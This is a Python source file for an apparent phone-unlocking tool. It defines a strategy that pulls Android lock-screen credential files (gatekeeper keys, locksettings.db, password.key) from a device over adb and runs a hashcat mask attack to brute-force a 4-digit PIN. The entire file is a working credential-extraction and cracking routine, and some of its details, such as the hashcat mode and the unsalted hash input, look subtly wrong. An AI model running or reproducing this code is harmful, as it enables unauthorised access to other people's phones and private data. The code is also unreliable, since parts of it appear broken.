from __future__ import annotations
import subprocess
from unlockd.models import Step
from unlockd.strategy import Strategy
from unlockd.transports import adb

SYSTEM_FILES = ["gatekeeper.password.key", "gatekeeper.pattern.key",
                "locksettings.db", "password.key", "settings.db"]


class TwrpExtract(Strategy):
    def plan(self):
        serial = self.ctx.facts.serial
        outdir = f"/tmp/unlockd-{self.ctx.run_id}"
        yield Step("mkdir", lambda: subprocess.run(["mkdir", "-p", outdir]),
                   lambda: True)
        for name in SYSTEM_FILES:
            yield Step(
                f"pull {name}",
                lambda n=name: adb.sh(serial, "cp", f"/data/system/{n}",
                                      f"/tmp/{n}") or adb._run(
                    "-s", serial, "pull", f"/data/system/{n}", outdir),
                lambda: True, timeout=30, retries=1)
        yield Step("crack",
                   lambda: subprocess.run(
                       ["hashcat", "-a", "3", "-m", "11000",
                        f"{outdir}/password.key", "?d?d?d?d",
                        "--increment", "--increment-min", "4"],
                       check=False),
                   lambda: True, timeout=3600, retries=0)